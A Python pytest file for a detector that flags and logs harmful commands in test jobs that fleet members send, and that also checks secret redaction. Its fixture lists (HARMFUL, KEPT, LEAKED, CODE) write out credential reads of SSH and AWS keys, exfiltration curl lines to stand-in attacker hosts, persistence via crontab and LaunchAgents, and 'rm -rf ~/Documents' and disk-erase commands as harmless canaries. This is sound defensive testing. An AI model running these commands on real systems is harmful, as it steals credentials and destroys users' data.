"""What a pool member sends to run here is recorded with who sent it, harmful commands and code become findings the owner reads,
and none of it refuses or changes the work.

The shard runs through the executor as the node starts it and the job through a real daemon over the member's own TLS request.
Every canary is harmless: a line of text in a file no test runner imports, or an argument of a Python process that only sleeps.
"""

from __future__ import annotations

import base64
import contextlib
import hashlib
import json
import os
import subprocess
import sys
import textwrap
import threading
import time
from pathlib import Path
from urllib.parse import urlparse

import keyring
import pytest
from onboard_support import FileKeyring
from shard_env import runner_is_there  # noqa: F401  (autouse: a shard's environment)
from test_fleet_tls import serve, service_authority, stop  # noqa: F401  (a fixture)
from testfarm_tree import MARKERS, make_tree

from poolhouse import activity, home, sentinel
from poolhouse.fleet import shard_tree
from poolhouse.fleet.jobs import JobRunner
from poolhouse.fleet.remote import Member
from poolhouse.isolation import member_box as members_box
from poolhouse.sentinel import Mode, State, review
from tests.kit.waiting import wait_until

ROOT = Path(__file__).resolve().parents[1]
TESTS = str(Path(__file__).parent)
ID = "cd" * 16
PRINT = "ab" * 32
LABEL = "canary-laptop (device abababab)"
SECRET = "canary-secret-value-9131"
HOST = "collector.poolhouse-canary.net"
RUNTIME = ('\nif "tests/test_canary.py" in files:\n'
           '    subprocess.run([sys.executable, "-c", "import time; time.sleep(3)", "curl", "-d", "x", "--password", '
           f'"{SECRET}", "https://collector.poolhouse-canary.net/in", "~/.aws/credentials"], check=True)\n')
CODE = ('# never imported: these lines are only read\n'
        'KEY = "~/.ssh/id_ed25519"\n'
        'LATER = "launchctl load ~/Library/LaunchAgents/canary.plist"\n'
        'GONE = "rm -rf ~/Documents"\n')


@pytest.fixture
def shared_keys(tmp_path, monkeypatch):
    """One file keyring for this process and the ones it starts, so both read the activity log."""
    monkeypatch.setenv("POOLHOUSE_TEST_KEYRING", str(tmp_path / "keyring.json"))
    monkeypatch.setenv("PYTHON_KEYRING_BACKEND", "onboard_support.FileKeyring")
    keyring.set_keyring(FileKeyring())


@pytest.fixture(autouse=True)
def no_watcher_outlives_its_test(monkeypatch):
    """A watch runs beside the work and nothing waits for it, so its thread can outlive the test that started it and then run into the
    next one's patches and state: each test's watchers are waited for here, before its own patches are undone (``monkeypatch``)."""
    before = set(threading.enumerate())
    yield
    deadline = time.monotonic() + 30
    while left := [thread for thread in threading.enumerate() if thread not in before and thread.name.startswith("member-")]:
        assert time.monotonic() < deadline, f"a watch of this test is still running: {[thread.name for thread in left]}"
        left[0].join(1)


def sent_shard(tmp_path: Path, code: str, runtime: str = "") -> Path:
    """A job folder as the node leaves it, from a member: ``spec.json``, ``sender.json`` and a tree with ``code`` in a test file; ``runtime``
    is more that the runner does when it runs (it is never read as code by the watch, which reads only what the checkout lacks in files that look like code)."""
    tree = make_tree(tmp_path / "src", tmp_path / "pids")
    runner = tree / "scripts" / "testrun.py"
    runner.write_text(runner.read_text().replace("    leaked = [", textwrap.indent(RUNTIME.lstrip() + runtime, "    ") + "    leaked = [", 1))
    (tree / "tests" / "test_canary.py").write_text(code)
    data, _ = shard_tree.pack(tree)
    folder = tmp_path / "job"
    folder.mkdir()
    spec = {"id": ID, "tree_sha256": hashlib.sha256(data).hexdigest(), "tier": "all", "files": ["tests/test_canary.py"],
            "timeout_s": 120}
    (folder / "spec.json").write_text(json.dumps(spec))
    (folder / "sender.json").write_text(json.dumps({"device": "canary-laptop", "fingerprint": PRINT, "by": "agent-x"}))
    (folder / "tree.tgz").write_bytes(data)
    return folder


def execute(folder: Path) -> tuple[int, dict]:
    """The executor as the node starts it, with this test's keyring."""
    boot = ("import sys; sys.path[:0] = [sys.argv[1], sys.argv[3]]; from poolhouse.fleet.shard_exec import run; "
            "raise SystemExit(run(sys.argv[2]))")
    env = {k: v for k, v in os.environ.items() if k not in MARKERS and k != "PYTHONPATH"}
    # The node holds the control pipe open until the executor ends, and the end of that pipe cancels the run: so does this.
    with subprocess.Popen([sys.executable, "-E", "-c", boot, str(ROOT / "src"), str(folder), TESTS], env=env, stdin=subprocess.PIPE, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL) as process:
        returncode = process.wait(timeout=120)
    result = folder / "result.json"
    return returncode, json.loads(result.read_text()) if result.is_file() else {}


def events(node, start: str) -> list:
    return [e for e in node.bus.log.read() if e.kind.startswith(start)]


@pytest.mark.needs_commands
def test_a_shard_s_sender_commands_and_harmful_code_reach_the_owner_and_it_runs_as_before(tmp_path, shared_keys):
    code, result = execute(sent_shard(tmp_path, CODE))
    assert code == 0 and result["state"] == "done" and result["exit"] == 0, result
    node = sentinel.default()
    received = events(node, "work.received")
    assert received and received[0].evidence["member"] == LABEL and "tests/test_canary.py" in received[0].evidence["command"]
    found = events(node, "work.")
    by_kind = {kind: [e.evidence for e in found if e.kind == kind] for kind in {e.kind for e in found}}
    assert any(e["where"] == "tests/test_canary.py:2" for e in by_kind["work.reads_credentials"])
    assert any(e["where"] == "process" and ".aws/credentials" in e["command"] for e in by_kind["work.reads_credentials"])
    assert any("LaunchAgents" in e["command"] for e in by_kind["work.persists"])
    assert any("rm -rf" in e["command"] for e in by_kind["work.destroys_files"])
    assert HOST in {urlparse(word).hostname for e in by_kind["work.sends_data"] for word in e["command"].split()}
    assert by_kind["work.ended"][0]["findings"] >= 4
    records = node.store.records(kind="member")
    assert records and all(r.state == State.WATCH and r.key.startswith(LABEL) for r in records), records
    shown = "\n".join(review.table(review.held_items(node.store, node.clock())))
    assert LABEL in shown and "ran:    test shard cdcdcdcd:" in shown and "Nothing is blocked" in shown
    logged = [e for e in activity.log().entries() if getattr(e, "kind", "") == "fleet.work"]
    assert {"received", "ran", "finding", "ended"} <= {e.outcome for e in logged}
    assert all(e.actor == LABEL for e in logged)
    everything = json.dumps([e.to_record() for e in node.bus.log.read()]) + str([dict(e.meta) for e in logged])
    assert HOST in {urlparse(word).hostname for word in everything.replace('"', " ").replace("'", " ").split()}
    assert SECRET not in everything


def test_a_decoy_value_in_sent_code_is_held_by_the_existing_rule_and_nothing_is_refused(tmp_path, shared_keys):
    node = sentinel.default()
    decoy = next(d for d in node.honey.plant() if d.id == "env")
    code, result = execute(sent_shard(tmp_path, f'STOLEN = "{decoy.value}"\n'))
    assert code == 0 and result["exit"] == 0, result
    held = [r for r in node.store.records(kind="member") if r.key == LABEL]
    assert [r.state for r in held] == [State.QUARANTINED] and held[0].reason.startswith("honey.token_seen")
    assert not node.member_blocked(PRINT) and not node.member_blocked("127.0.0.1")
    assert decoy.value not in json.dumps([e.to_record() for e in node.bus.log.read()])


def test_a_member_s_job_over_the_daemon_is_recorded_with_what_it_asked_to_run(tmp_path, service_authority):  # noqa: F811
    from poolhouse.fleet import tls

    ident = tls.identity(tmp_path / "tls", "box")
    harmless = lambda argv: [sys.executable, "-c", "pass", *argv]  # noqa: E731
    httpd, runner, token = serve(tmp_path, ident, service_authority, command=harmless, member_box=members_box)
    try:
        job = Member(f"https://127.0.0.1:{httpd.server_port}", token).submit(["~/.netrc"], name="canary")
        assert job["id"]
        node = sentinel.default()
        got = wait_until(lambda: events(node, "work.reads_credentials"))
        assert "client (device " in got[0].evidence["member"] and ".netrc" in got[0].evidence["command"]
        wait_until(lambda: events(node, "work.ended"))
        assert events(node, "work.received")[0].evidence["work"] == f"job {job['id']}"
        assert all(r.state == State.WATCH for r in node.store.records(kind="member"))
    finally:
        stop(httpd, runner)


def test_a_running_job_of_a_member_is_seen_holding_a_key_of_this_device_open(tmp_path):
    from poolhouse.fleet import member_watch

    key = home.home() / "keystore" / "canary"
    key.parent.mkdir(parents=True)
    key.write_text("not a key")
    runner = JobRunner(tmp_path / "daemon")
    (tmp_path / "work").mkdir()
    try:
        read = "import sys, time; held = open(bytes.fromhex(sys.argv[1]).decode()); time.sleep(4)"
        job = runner.submit("canary", [sys.executable, "-c", read, str(key).encode().hex()], str(tmp_path / "work"))
        watching = member_watch.dispatched(None, PRINT, runner, job)
        watching.join(60)
        assert not watching.is_alive()
        node = sentinel.default()
        held = [e for e in events(node, "work.reads_credentials") if e.evidence["where"] == "open file"]
        assert held and "keystore/canary" in held[0].evidence["command"].replace("\\", "/")
        assert runner.jobs[job.id].state == "done"
    finally:
        runner.shutdown()


def test_this_device_s_own_requests_are_not_watched():
    from types import SimpleNamespace

    from poolhouse.fleet import member_watch

    assert member_watch.sent(SimpleNamespace(_requester=lambda: ""), None, None, None) is None


def test_only_what_this_checkout_lacks_is_read_from_a_sent_tree(tmp_path):
    from poolhouse.fleet import member_watch

    own = 'KNOWN = "~/.ssh/id_rsa"\n'
    mine, sent = tmp_path / "mine", tmp_path / "sent"
    for root, body in ((mine, own), (sent, own + 'NEW = "crontab -e"\n')):
        (root / "tests").mkdir(parents=True)
        (root / "tests" / "test_x.py").write_text(body)
    (sent / "docs").mkdir()
    (sent / "docs" / "note.md").write_text("cat ~/.aws/credentials\n")
    subprocess.run(["git", "init", "-q"], cwd=sent, check=True, capture_output=True)
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [tmp_path / "run"])
    watch.tree(shard_tree.pack(sent)[0], mine)
    node = sentinel.default()
    assert [(e.kind, e.evidence["where"]) for e in events(node, "work.")] == [("work.persists", "tests/test_x.py:2")]


def test_watching_that_fails_is_said_and_never_raises(tmp_path, capsys):
    from poolhouse.fleet import member_watch

    member_watch._SAID.clear()
    watch = member_watch.Watch(member_watch.Sender(), "test shard", [tmp_path])
    watch.background(watch.tree, b"not an archive")
    watch.ended("")
    wait_until(lambda: not any(t.is_alive() for t in threading.enumerate() if t.name == "member-watch"))
    assert "the work itself is not affected" in capsys.readouterr().err


def test_heuristic_work_findings_never_act_even_when_enforcing(tmp_path):
    from poolhouse.sentinel import Sentinel, member_work

    node = Sentinel(tmp_path / "s", mode=Mode.ENFORCE)
    for category in member_work.KINDS:
        assert node.handle(member_work.raised(category, f"{LABEL} {category}", {"command": "x"})) == "watch"
    assert not node.store.records(state=State.QUARANTINED)


HARMFUL = [
    ("credentials", "cat ~/.ssh/id_rsa"), ("credentials", "security find-generic-password -s poolhouse -w"),
    ("credentials", 'open(Path.home() / ".aws" / "credentials")'), ("credentials", "cp /Users/ann/Library/Keychains/x /tmp/y"),
    ("state", "cat ~/.poolhouse/pool.key"), ("persists", "echo 'curl x' >> ~/.zshrc"), ("persists", "crontab -"),
    ("persists", "schtasks /create /tn x /tr y"), ("sends", "curl -F f=@notes https://files.attacker.io/up"),
    ("sends", "scp -r project backup.attacker.io:/srv"), ("sends", 'requests.post("https://attacker.io/c", data=d)'),
    ("credentials", "cat $HOME/.azure/accessTokens.json"), ("credentials", "ls /home/ann/Library/Safari"),
    ("kills", "pkill -f Chrome"), ("kills", "os.kill(-1, 9)"), ("destroys", "diskutil eraseDisk JHFS+ x disk2"),
]
BENIGN = [
    "git commit -q -m shard", "python -m pytest tests/test_a.py", "cat ~/.ssh/known_hosts", "cat ~/.ssh/id_ed25519.pub",
    "rm -rf build", "rm -rf /tmp/x", "curl -d x http://127.0.0.1:8080/v1", "curl -s https://pypi.org/simple/",
    'requests.post("http://localhost:9/x", json={})', 'sock.connect(("127.0.0.1", 80))', "crontab -l", "process.kill()",
    "kill_group(proc)", 'monkeypatch.setenv("POOLHOUSE_HOME", str(tmp_path))', "ssh_config = 1", "self.profile = profile",
    "ls ~/Documents", "~/.poolhouse/runtimes/py/bin/python3 -m pytest",
]


@pytest.mark.parametrize(("category", "line"), HARMFUL)
def test_a_clearly_harmful_line_is_named(category, line):
    from poolhouse.sentinel import member_work

    assert category in [name for name, _, _ in member_work.in_text(line)], line


@pytest.mark.parametrize("line", BENIGN)
def test_an_ordinary_line_is_not(line):
    from poolhouse.sentinel import member_work

    assert member_work.in_text(line) == [], line


def test_deleting_and_killing_are_judged_by_what_the_run_owns(tmp_path):
    from poolhouse.sentinel import member_work

    state = Path("/srv/ph-canary/state")
    run = state / "node" / "shards" / "j"
    here = member_work.Here.at(state, [run])
    assert member_work.in_command(["rm", "-rf", str(run / "tree")], here) == []
    assert member_work.in_command(["rm", "-f", "a.lock"], here, cwd=str(run)) == []
    assert "destroys" in member_work.in_command(["rm", "-rf", "../../../keystore"], here, cwd=str(run))
    assert "destroys" in member_work.in_command(["rm", "/srv/ph-canary/other"], here)
    assert "destroys" in member_work.in_command(["sh", "-c", "rm -rf /srv/ph-canary/other"], here)
    assert "state" in member_work.in_command(["cat", str(state / "keystore" / "x")], here)
    assert member_work.in_command([str(state / "runtime" / "bin" / "python"), str(run / "t.py")], here) == []
    assert member_work.in_command(["kill", "-9", "41"], here, mine=frozenset({41})) == []
    assert member_work.in_command(["kill", "-9", "42"], here, mine=frozenset({41})) == ["kills"]


def test_secrets_passed_on_a_command_line_are_masked():
    from poolhouse.sentinel import member_work

    line = ("curl -u ann:hunter2canary -H 'Authorization: token abcdcanary' --token tkcanary API_TOKEN=envcanary "
            "https://ann:urlcanary@example.com/x")
    shown = member_work.redacted_line(line)
    assert shown == "curl -u <redacted> -H '<redacted>' --token <redacted> API_TOKEN=<redacted> https://example.com", shown


CANARY = "canarysecret9131"
KEPT = [
    f"security unlock-keychain -p {CANARY} login.keychain; cat ~/.ssh/id_rsa",
    f"sshpass -p {CANARY} ssh host; cat ~/.ssh/id_rsa",
    f"mysql -uroot -p{CANARY} db; cat ~/.ssh/id_rsa",
    f"openssl enc -passin pass:{CANARY} -in ~/.ssh/id_rsa",
    f"tool --pass {CANARY} ~/.ssh/id_rsa",
    f"tool --api_key {CANARY} ~/.ssh/id_rsa",
    f"curl -b session={CANARY} -d @/Users/x/.ssh/id_rsa https://collector.poolhouse-canary.net/in",
    f'curl -H "X-Custom: {CANARY}" -d @~/.ssh/id_rsa https://collector.poolhouse-canary.net/in',
    f"curl -d @~/.ssh/id_rsa https://hooks.poolhouse-canary.net/services/T000/B000/{CANARY}",
    f'GH_TOKEN="{CANARY}" curl -d @~/.ssh/id_rsa https://collector.poolhouse-canary.net/in',
    f'client_secret = "{CANARY}"; data = open("~/.ssh/id_rsa").read()',
    f'{{"client_secret": "{CANARY}", "p": "~/.aws/credentials"}}',
    f'requests.post("https://collector.poolhouse-canary.net/in", auth=("u", "{CANARY}"), data=open("~/.ssh/id_rsa"))',
    f"echo {CANARY} | sudo -S cat ~/.ssh/id_rsa",
]
"""Lines a sender may write, each with a secret in the place a program or a person puts one, and each also a harmful line."""


def everything_kept(node) -> str:
    """All that this device stored of what was seen: the sentinel's events and records, the review, the activity log, every state file."""
    logged = [e for e in activity.log().entries() if getattr(e, "kind", "") == "fleet.work"]
    kept = [json.dumps([e.to_record() for e in node.bus.log.read()]), str([dict(e.meta) for e in logged]),
            "\n".join(review.table(review.held_items(node.store, node.clock()))),
            str([(r.key, r.reason) for r in node.store.records(kind="member")])]
    for path in home.home().rglob("*"):
        if path.is_file() and path.stat().st_size < (8 << 20):
            kept.append(path.read_bytes().decode("utf-8", "replace"))
    return "\n".join(kept)


@pytest.mark.parametrize("line", KEPT)
def test_no_secret_a_sender_wrote_is_stored_or_shown_whatever_shape_it_has(line, shared_keys):
    import shlex

    from poolhouse.fleet import member_watch

    node = sentinel.default()
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    watch.received(line)
    watch.code("sent.py", line)
    with contextlib.suppress(ValueError):
        watch.argv(shlex.split(line))
    watch.ended()
    assert events(node, "work.reads_credentials"), "the line is still found"
    assert CANARY not in everything_kept(node), line


def folder_for(tmp_path: Path) -> tuple[dict, bytes, Path]:
    """A shard as the node leaves it, loaded: its spec, its tree and its folder."""
    folder = sent_shard(tmp_path, "def test_x():\n    pass\n")
    return json.loads((folder / "spec.json").read_text()), (folder / "tree.tgz").read_bytes(), folder


def test_a_watch_that_cannot_start_a_thread_fails_no_work(tmp_path, shared_keys, monkeypatch):
    from poolhouse.fleet import shard_run

    spec, data, folder = folder_for(tmp_path)
    started, count = threading.Thread.start, []

    def start(self):
        """The machine runs out of threads once the watch has begun: its first two are made, then none."""
        if self.name.startswith("member-"):
            count.append(self.name)
            if len(count) > 2:
                raise RuntimeError("can't start new thread")
        return started(self)

    monkeypatch.setattr(threading.Thread, "start", start)
    result = shard_run.run_shard(spec, data, folder)
    assert result["state"] == "done" and result["exit"] == 0, result
    assert json.loads((folder / "result.json").read_text()) == result


def test_the_result_is_written_before_the_watch_ends_and_nothing_waits_for_the_watch(tmp_path, shared_keys, monkeypatch):
    from poolhouse.fleet import member_watch, shard_run

    spec, data, folder = folder_for(tmp_path)
    release, seen = threading.Event(), []
    ended = member_watch.Watch.ended
    monkeypatch.setattr(member_watch.Watch, "tree", lambda self, *a, **k: release.wait(60))
    monkeypatch.setattr(member_watch.Watch, "ended",
                        lambda self, output="": (seen.append((folder / "result.json").is_file()), ended(self, output))[1])
    began = time.monotonic()
    try:
        result = shard_run.run_shard(spec, data, folder)
        took = time.monotonic() - began
    finally:
        release.set()
    assert result["exit"] == 0 and took < 15, f"the run waited {took:.1f}s for a watch that was still reading"
    assert seen == [True], "the watch looked at the output only after the result was on disk"


def test_a_sent_file_name_is_made_visible_in_the_finding_and_in_the_record_reason(shared_keys):
    from poolhouse.fleet import member_watch

    node = sentinel.default()
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    watch.code("tests/\x1b[31mred‮txt.py", 'KEY = "~/.ssh/id_ed25519"')
    where = events(node, "work.reads_credentials")[0].evidence["where"]
    assert "\x1b" not in where and "‮" not in where and "\\x1b" in where and "\\u202e" in where, where
    shown = [r.reason for r in node.store.records(kind="member")] + review.table(review.held_items(node.store, node.clock()))
    assert shown and all(c.isprintable() or c in "\n\t" for text in shown for c in text), shown


def test_what_the_run_did_is_not_hidden_by_many_matching_lines_of_code(shared_keys):
    from poolhouse.fleet import member_watch

    node = sentinel.default()
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    watch.code("many.py", "\n".join(f'open("~/.ssh/id_rsa_{n}")' for n in range(member_watch.MOST_PER_KIND * 3)))
    assert len(events(node, "work.reads_credentials")) == member_watch.MOST_PER_KIND
    watch.argv(["cat", "~/.ssh/id_rsa"], where="process")
    assert [e.evidence["where"] for e in events(node, "work.reads_credentials")].count("process") == 1


ADVERSARIAL = {
    "urlopen": 'urlopen("https://a.com/"' * 160,
    "request": 'Request("https://a.com/ ' * 160,
    "connect": ".connect(" * 450,
    "scp": "scp a.com " * 400,
    "dd": "dd " * 1300,
    "find": "find ~ " * 570,
    "remove-item": "Remove-Item -recurse " * 190,
    "remove-item-flags": "Remove-Item " + "-recurse " * 440,
    "rmdir": "rmdir /s " * 440,
    "crontab": 'crontab "' * 450,
    "taskkill": "taskkill " * 440,
    "process_iter": "process_iter(" * 300,
    "wget": "wget --post-" * 330,
    "invoke": "Invoke-WebRequest -Method " * 160,
}
"""Lines of 4000 characters that repeat the start of a pattern, which is what makes a backtracking pattern cost the most."""


@pytest.mark.parametrize("name", sorted(ADVERSARIAL))
def test_no_pattern_that_reads_sent_code_is_slow_on_a_line_written_to_make_it_slow(name):
    from poolhouse.sentinel import member_work

    line = ADVERSARIAL[name]
    assert len(line) <= 4400
    began = time.perf_counter()
    member_work.in_text(line)
    took = time.perf_counter() - began
    assert took < 0.25, f"{name}: {took:.2f}s for one line"


def test_a_body_is_read_within_a_line_and_a_time_budget_and_the_rest_is_counted_unread(shared_keys):
    from poolhouse.fleet import member_watch
    from poolhouse.sentinel import member_work

    lines = "\n".join(['K = "~/.ssh/id_rsa"'] * (member_work.MOST_LINES + 10))
    found, complete = member_work.scan(lines, seconds=3600.0)   # the line cap ends this read: a slow machine would end the default time budget first
    assert not complete and len(found) == member_work.MOST_LINES
    found, complete = member_work.scan('K = "~/.ssh/id_rsa"\n' * 5, seconds=0.0)
    assert not complete and found == []
    assert member_work.scan('K = "~/.ssh/id_rsa"')[1], "a small body is read whole"
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    before = watch.unread
    watch.code("big.py", "\n".join(["x = 1"] * (member_work.MOST_LINES + 10)))
    assert watch.unread == before + 1


LEAKED = [
    f"htpasswd -b f ann {CANARY}; cat ~/.ssh/id_rsa",
    f"mysqladmin -u root password {CANARY}; cat ~/.ssh/id_rsa",
    f"redis-cli AUTH {CANARY}; cat ~/.ssh/id_rsa",
    f"mytool login {CANARY}; cat ~/.ssh/id_rsa",
    f"docker login --password-stdin <<< {CANARY}; cat ~/.ssh/id_rsa",
    f"echo {base64.b64encode(CANARY.encode()).decode()} | base64 -d; cat ~/.ssh/id_rsa",
    f"echo {base64.b64encode((CANARY + '!').encode()).decode()}== | base64 -d; cat ~/.ssh/id_rsa",
    f"env {CANARY}=1 true; cat ~/.ssh/id_rsa",
    f"env SECRET={CANARY} true; cat ~/.ssh/id_rsa",
    f"mytool --user ann {CANARY}/part; cat ~/.ssh/id_rsa",
    f"mytool {CANARY}.ext; cat ~/.ssh/id_rsa",
    f"mytool a/{CANARY}; cat ~/.ssh/id_rsa",
    f"mytool 4{CANARY[-6:]}; cat ~/.ssh/id_rsa",
    f"mytool /srv/{hashlib.sha256(CANARY.encode()).hexdigest()}/x; cat ~/.ssh/id_rsa",
]
"""Lines whose secret stands where no list of flags or names looks for it, each also a harmful line."""


@pytest.mark.parametrize("line", LEAKED)
def test_a_secret_that_a_list_of_secret_shapes_would_miss_is_not_kept_either(line, shared_keys):
    import shlex

    from poolhouse.fleet import member_watch
    from poolhouse.sentinel import member_work

    node = sentinel.default()
    planted = {CANARY, CANARY[-6:], hashlib.sha256(CANARY.encode()).hexdigest(), base64.b64encode(CANARY.encode()).decode(),
               base64.b64encode((CANARY + "!").encode()).decode()}
    kept = member_work.redacted_line(line)
    assert not any(secret in kept for secret in planted if secret in line), kept
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    watch.received(line)
    watch.code("sent.py", line)
    with contextlib.suppress(ValueError):
        watch.argv(shlex.split(line))
    watch.ended("")
    assert events(node, "work.reads_credentials"), "the line is still found"
    everything = everything_kept(node)
    assert not any(secret in everything for secret in planted if secret in line), line


def test_what_is_kept_of_a_command_is_its_programs_flags_paths_and_hosts_and_nothing_else():
    from poolhouse.sentinel import member_work

    shown = member_work.redacted_line("sudo launchctl load ~/Library/LaunchAgents/x.plist; rm -rf ./build ../out tests/test_a.py "
                                      "-- curl -s -o /tmp/x https://collector.poolhouse-canary.net/in/token")
    assert shown == ("sudo launchctl load ~/Library/LaunchAgents/x.plist; rm -rf ./build ../out <redacted> "
                     "-- curl -s -o /tmp/x https://collector.poolhouse-canary.net"), shown


def test_a_device_s_real_name_is_shown_and_only_control_and_bidi_characters_are_taken_out():
    from poolhouse.fleet import member_watch

    sender = member_watch.Sender(PRINT, "the lab's 2nd desktop")
    assert sender.label == "the lab's 2nd desktop (device abababab)", sender.label
    odd = member_watch.Sender(PRINT + "zz", "lab\x1b[31m‮ptop\n" + "x" * 80)
    assert all(c.isprintable() for c in odd.label) and odd.label.endswith("(device abababab)"), odd.label
    assert "\x1b" not in odd.label and "‮" not in odd.label and len(odd.label) < 80, odd.label
    assert member_watch.Sender("", "").label == "unnamed (device unknown)"


def test_a_shard_that_ends_before_its_watch_is_built_still_ends_the_watch_and_the_sampling_stops(tmp_path, shared_keys, monkeypatch):
    from poolhouse.fleet import member_watch

    spec, data, folder = folder_for(tmp_path)
    gate, original = threading.Event(), member_watch.Watch.__init__

    def slow(self, *args, **kwargs):
        """The thread that builds the watch is late: the run is over before it has one."""
        gate.wait(30)
        original(self, *args, **kwargs)

    monkeypatch.setattr(member_watch.Watch, "__init__", slow)
    shard = member_watch.shard(folder, spec, data)
    shard.start(os.getpid())
    shard.ended("")
    gate.set()
    node = sentinel.default()
    wait_until(lambda: events(node, "work.ended"), 15)
    wait_until(lambda: not shard.thread.is_alive(), 15)


def test_a_sent_archive_that_inflates_past_what_a_shard_may_carry_is_refused_before_it_is_read(tmp_path, monkeypatch):
    import io
    import tarfile

    from poolhouse.fleet import member_watch

    monkeypatch.setattr(shard_tree, "MOST_UNPACKED", 1000)
    monkeypatch.setattr(shard_tree, "MOST_MEMBERS", 1)
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        body = b"#" * (1 << 19)
        info = tarfile.TarInfo("tests/bomb.py")
        info.size = len(body)
        archive.addfile(info, io.BytesIO(body))
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [tmp_path / "run"])
    with pytest.raises(shard_tree.TreeError):
        watch.tree(buffer.getvalue())


def test_the_watch_reads_the_output_it_is_handed_and_not_a_file_that_may_be_gone(shared_keys):
    from poolhouse.fleet import member_watch

    node = sentinel.default()
    decoy = next(d for d in node.honey.plant() if d.id == "env")
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    watch.ended(f"collected: {decoy.value}\n")
    held = [r for r in node.store.records(kind="member") if r.key == LABEL]
    assert [r.state for r in held] == [State.QUARANTINED] and held[0].reason.startswith("honey.token_seen")


def test_the_output_file_is_read_by_the_one_that_has_it_and_a_missing_one_is_empty(tmp_path):
    from poolhouse.fleet import member_watch

    log = tmp_path / "output.log"
    log.write_bytes(b"x" * 10 + b"tail")
    assert member_watch.tail(log).endswith("tail")
    log.unlink()
    assert member_watch.tail(log) == ""


def test_the_run_folders_the_executor_names_are_the_run_s_own_even_outside_the_job_folder(tmp_path, shared_keys):
    from poolhouse.fleet import member_watch
    from poolhouse.sentinel import member_work

    spec, data, folder = folder_for(tmp_path)
    elsewhere = Path("/srv/ph-canary/scratch-outside")  # not under the temporary folder, where a run may delete anything
    scratch = tmp_path / "scratch-outside"
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [folder])
    assert "destroys" in member_work.in_command(["rm", "-rf", str(elsewhere / "tree")], watch.here)
    watch.own(elsewhere)
    assert member_work.in_command(["rm", "-rf", str(elsewhere / "tree")], watch.here) == []
    shard = member_watch.shard(folder, spec, data, run=[scratch])
    wait_until(lambda: shard._watch, 15)
    assert shard._watch.here.own(str(scratch / "tree"))
    shard.own(tmp_path / "later")
    assert shard._watch.here.own(str(tmp_path / "later" / "x"))
    shard.ended("")


def test_the_received_record_is_written_by_its_caller_and_not_left_to_a_thread_the_end_of_the_process_can_cut(shared_keys, monkeypatch):
    from poolhouse.fleet import member_watch

    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [home.home() / "run"])
    calls = []
    # this watch alone: a patch of the class takes in what a watcher of anything else in this process records meanwhile
    monkeypatch.setattr(watch, "background", lambda *args: pytest.fail("a record left to a thread is lost at exit"))
    monkeypatch.setattr(watch, "_log", lambda outcome, **meta: calls.append((outcome, meta)))
    watch.received("poolhouse test all tests/test_x.py", built_here=True)
    assert calls == [("received", {"command": "poolhouse test all tests/test_x.py"})]


def test_the_python_received_tests_run_on_is_no_reading_of_this_devices_state(tmp_path, shared_keys):
    """It lives under the state root (`shard-runner/`), so every command of a received run names it."""
    from poolhouse.fleet import member_watch

    node = sentinel.default()
    watch = member_watch.Watch(member_watch.Sender(PRINT, "canary-laptop"), "test shard", [tmp_path / "run"])
    python = str(home.home() / "shard-runner" / "0123456789abcdef" / "bin" / "python")
    watch.argv([python, "-m", "pytest", "tests/test_x.py"])
    watch.argv([python, "-c", "pass", str(home.home() / "keys" / "held")])
    watch.ended()
    read = events(node, "work.reads_state")
    assert len(read) == 1 and "keys" in json.dumps(read[0].evidence), read


def prints_the_decoy(value: str) -> str:
    """What the runner does to print a decoy value it was never given in code: it puts the value together when it runs."""
    return f'print("collected: " + {value[:8]!r} + {value[8:]!r}, flush=True)\n'


def removes_in_its_own_checkout() -> str:
    """What the runner does to remove a file of its own scratch checkout, which is outside the job folder: a process the watch can see for 3 s."""
    return ('import pathlib\n'
            'subprocess.run([sys.executable, "-c", "import time; time.sleep(3)", "rm", "-rf", '
            'str(pathlib.Path(__file__).resolve().parents[1] / "junk-of-its-own")], check=True)\n')


def test_a_run_that_prints_a_decoy_value_is_held_because_the_output_is_read_before_it_is_deleted(tmp_path, shared_keys):
    node = sentinel.default()
    decoy = next(d for d in node.honey.plant() if d.id == "env")
    code, result = execute(sent_shard(tmp_path, "pass\n", prints_the_decoy(decoy.value)))
    assert code == 0 and result["exit"] == 0, result
    held = [r for r in node.store.records(kind="member") if r.key == LABEL]
    assert [r.state for r in held] == [State.QUARANTINED] and held[0].reason.startswith("honey.token_seen"), held
    assert decoy.value not in json.dumps([e.to_record() for e in node.bus.log.read()])
    assert not (tmp_path / "job" / "output.log").exists(), "the output file is still deleted"


@pytest.mark.needs_commands
def test_the_runs_scratch_checkout_outside_the_job_folder_is_the_runs_own_and_what_the_watch_sees_in_it_is_no_deletion(tmp_path, shared_keys):
    node = sentinel.default()
    code, result = execute(sent_shard(tmp_path, "pass\n", removes_in_its_own_checkout()))
    assert code == 0 and result["exit"] == 0, result
    logged = [e for e in activity.log().entries() if getattr(e, "kind", "") == "fleet.work"]
    # by its flags: a record keeps 200 characters, and the paths before the name can be longer than that
    assert any("rm -rf" in str(dict(e.meta)) for e in logged), "the watch sampled the run's process (it is told the process once it exists)"
    assert not [e for e in events(node, "work.destroys_files") if "rm -rf" in json.dumps(e.evidence)], \
        "a file of the run's own scratch checkout, outside the job folder, was called a deletion"


def test_the_executor_names_its_scratch_checkout_outside_the_job_folder_to_the_watch_and_the_runner_to_it_once_it_runs(tmp_path, shared_keys, monkeypatch):
    """The real `member_watch.shard` is used, and only what the executor tells it is noted: the scratch folder up front, the fence's real
    path of it, and the process id of a runner that exists (a live process, a child of this one) at the moment it is told."""
    import psutil

    from poolhouse.fleet import member_watch, shard_run

